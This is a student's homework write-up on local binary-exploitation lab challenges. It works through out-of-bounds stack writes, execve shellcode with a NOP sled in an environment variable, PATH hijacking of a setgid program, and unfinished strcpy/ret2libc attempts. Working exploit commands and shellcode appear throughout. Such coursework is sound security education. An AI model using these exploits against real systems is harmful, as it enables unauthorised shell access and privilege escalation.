# HW 2 - Writeup

Name: Jacob Brown

Unity ID: jhbrown6

## Level 1

**Vulnerability: Out-of-bounds stack array write (arbitrary write primitive)**

### Analysis

The program takes two arguments — an index and a value — and writes the value
into a stack-allocated array with no bounds checking. The index is parsed with
`strtol` (signed), so negative indices are valid. The binary was compiled with
no stack canary (`-fno-stack-protector`) and no PIE (`-fno-pie`), so all
addresses are fixed.

Inspecting the disassembly, a `debug` function exists at `0x4011e9` that calls
`execl("/bin/sh", ...)` but is never invoked normally. The stack layout in
`main` is:
```
rbp-0x50 = stack_array[0]   (index 0)
...
rbp-0x18 = stack_array[6]   (index 6, last valid)
rbp+0x00 = saved rbp
rbp+0x08 = return address   <- index 11 from array base
```

The write is computed as `*(array_base + index*8) = value` with no bounds
check. Index 11 resolves to `rbp-0x50 + 11*8 = rbp+0x08`, exactly the return
address slot.

### Exploit
```bash
./level01 11 0x4011e9
```

- Index `11` targets the return address slot
- Value `0x4011e9` is the address of the `debug` function
- When `main` returns, execution redirects to `debug` which calls
  `execl("/bin/sh")`
```
$ l33t
Woot! Congratulations you broke this level!
```

---

## Level 2

**Vulnerability: Out-of-bounds stack array write with shellcode injection**

### Analysis

Same OOB write primitive as level 1, but no win function exists. Running
`readelf -l ./level02 | grep GNU_STACK` showed `RWE` — the stack is
executable, enabling shellcode injection.

Key findings:

- `strtoul` correctly returns full 64-bit values despite `printf("%d")`
  displaying truncated output — confirmed in GDB that the 64-bit store
  instruction `mov %rdx,-0x50(%rbp,%rax,8)` writes the full value correctly
- No ASLR on the server, so stack addresses are deterministic
- Writing shellcode into the global `.data` table across multiple runs failed
  because each run reloads the global table to the stack via `loadTable()`
- The shell's `$()` substitution strips null bytes, preventing direct argv
  delivery of shellcode

The solution was to place shellcode in an environment variable (`EGG`) with a
large NOP sled, then use the OOB write to redirect the return address into it.

### Shellcode

x86-64 `execve("/bin/sh", NULL, NULL)`:
```python
shellcode = (
    b"\x48\x31\xd2"                               # xor rdx, rdx
    b"\x48\xbb\x2f\x2f\x62\x69\x6e\x2f\x73\x68"  # mov rbx, '//bin/sh'
    b"\x48\xc1\xeb\x08"                           # shr rbx, 8
    b"\x53"                                       # push rbx
    b"\x48\x89\xe7"                               # mov rdi, rsp
    b"\x48\x31\xc0"                               # xor rax, rax
    b"\x50"                                       # push rax
    b"\x57"                                       # push rdi
    b"\x48\x89\xe6"                               # mov rsi, rsp
    b"\xb0\x3b"                                   # mov al, 59
    b"\x0f\x05"                                   # syscall
)
```

### Exploit Steps
```bash
# Place shellcode in environment with 200-byte NOP sled
export EGG=$(printf '\x90%.0s' {1..200})$(printf shellcode bytes)

# Brute-force scan to find EGG address at runtime
python3 << 'EOF'
import subprocess
base = 0x7fffffffef00
for offset in range(-300, 300, 8):
    addr = base + offset
    result = subprocess.run(
        ['./level02', '11', hex(addr)],
        capture_output=True, timeout=2,
        cwd='/var/challenges/level02'
    )
    if result.returncode == 0:
        print(f'SUCCESS at {hex(addr)}')
EOF

# Use a working address found by the scan
./level02 11 0x7fffffffee84
```

Index 11 overwrites the return address. Execution lands in the NOP sled and
slides into the shellcode, spawning `/bin/sh`.
```
$ l33t
Woot! Congratulations you broke this level!
```

---

## Level 3

**Vulnerability: PATH hijacking via `system()` with unsanitized command**

### Analysis

Disassembling `main` revealed the following program logic:
```c
puts("you are:");
sleep(1);
system("id");        // prints uid/gid — uses PATH to find 'id'
putchar('\n');

if (getuid() == 0) {
    system("echo 'Hello Mr. Admin, here is your shell:'");
    system("/bin/sh");
} else {
    system("echo 'Access Denied'");
}
```

The program grants a shell only if `getuid() == 0` (root). Since the binary is
`setgid` (not `setuid`), `getuid()` always returns the unprivileged user ID,
so the admin branch is never reached normally.

However, `system("id")` calls `/bin/sh -c id`, which searches `PATH` for the
`id` executable. Since we control the environment, we can place a malicious
`id` script earlier in `PATH` — a classic **PATH hijacking** attack.

### Exploit
```bash
# Create fake 'id' binary in /tmp (a writable directory)
echo "/bin/sh" > /tmp/id
chmod +x /tmp/id

# Prepend /tmp to PATH so our fake 'id' is found first
export PATH=/tmp:$PATH

# Run the vulnerable binary
/var/challenges/level03/level03
```

When the program calls `system("id")`, the shell resolves `id` to `/tmp/id`
instead of `/usr/bin/id`, executing `/bin/sh` with the program's elevated
group privileges.
```
$ l33t
Woot! Congratulations you broke this level!
```

## Level 4

**Vulnerability: Stack buffer overflow via `strcpy` in `checkpwd` (attempted
ret2libc)**

### Analysis

The program takes a password and username as arguments and checks the password
against `/usr/share/dict/words`. Inside `checkpwd`, the password is copied
into a 528-byte local buffer using the unsafe `strcpy` with no bounds check.

In `main`, both arguments are copied with `strncpy` (limit `0x200`) into
contiguous stack buffers with no null terminator between them. When `checkpwd`
calls `strcpy`, it treats both buffers as one continuous string and copies up
to 1024 bytes into the 528-byte buffer — overflowing by 496 bytes.

The return address offset was confirmed in GDB using a cyclic pattern: **536
bytes** from the start of the destination buffer (512 bytes of password + 24
bytes of username).

Since the stack is non-executable (`GNU_STACK RW`) and no PIE is present, the
intended approach was **ret2libc** with libc fixed at `0x00007ffff7dc6000`.

### The Problem: strcpy and Null Bytes

All 64-bit libc addresses contain `\x00\x00` in their two highest bytes.
`strcpy` stops at the first null it encounters, so only the first gadget in
the ROP chain ever gets written to the stack — the rest is never reached.

We attempted to work around this by:

- Passing the payload via a C `execve` wrapper to avoid shell null-stripping
- Finding null-free gadgets in libc (addresses with no nulls in the low 6
  bytes) — these existed but `strcpy` still terminated after the first one
- Overflowing `main`'s return address via the `strncpy` path — this fell 8
  bytes short of the return address

### Approaches Attempted

**Approach 1: Shell argument substitution**
Passing the payload via `$(python3 -c "...")` in bash strips null bytes before
they reach the program. The shell printed `warning: command substitution:
ignored null byte in input` and the payload was truncated.

**Approach 2: C wrapper using execve**
A C program called `execve` directly to pass the null-containing payload as
`argv[1]`, bypassing the shell. This successfully delivered the payload with
null bytes intact, confirmed by GDB showing the correct addresses on the stack.
However `strcpy` inside `checkpwd` still stopped at the first null byte in the
ROP chain.

**Approach 3: Null-free gadgets**
We searched for gadgets in libc whose full 8-byte address contained no null
bytes in the low 6 bytes (since bytes 6-7 are `\x00\x00` for all addresses in
the `0x7ffff7xxxxxx` range and are already zero in memory). This worked for
the first gadget but `strcpy` still stopped after writing it, since it appends
a null terminator after the 6 non-null bytes.

**Approach 4: strncpy path in main**
`strncpy` in `main` copies with null bytes up to its `0x200` limit. However,
`main`'s return address sits `0x408` bytes from the start of `mypwd` — 8 bytes
beyond the combined `0x400` bytes of the two `strncpy` calls. We were 8 bytes
short of reaching the return address via this path.
